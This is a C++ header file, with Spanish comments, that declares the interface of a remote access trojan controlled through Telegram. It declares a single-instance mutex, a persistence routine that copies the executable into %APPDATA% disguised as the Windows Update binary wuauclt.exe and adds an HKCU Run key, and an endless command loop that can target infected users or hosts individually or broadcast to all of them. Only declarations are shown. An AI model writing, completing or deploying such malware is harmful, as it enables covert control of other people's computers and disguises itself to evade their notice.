#pragma once
#include <string>

// Agente residente Telegram: loop getUpdates con comandos por objetivo.
// IDs: user, host o user@host (case-insensitive), mas "all" para broadcast.

// Si ya hay una instancia residente, devuelve false (el llamador debe salir).
bool ClaimRatInstance();
// Libera el mutex de instancia (usado por /update antes de relanzar).
void ReleaseRatInstance();
// Copia el exe a %APPDATA% + Run key HKCU (best effort, sin crash).
void InstallRatPersistence();
// Ruta de la copia persistente (%APPDATA%\Microsoft\Windows\Update\wuauclt.exe).
std::string RatPersistPath();
// Bucle infinito de comandos. No retorna.
void RunRat(const std::string& user, const std::string& host);
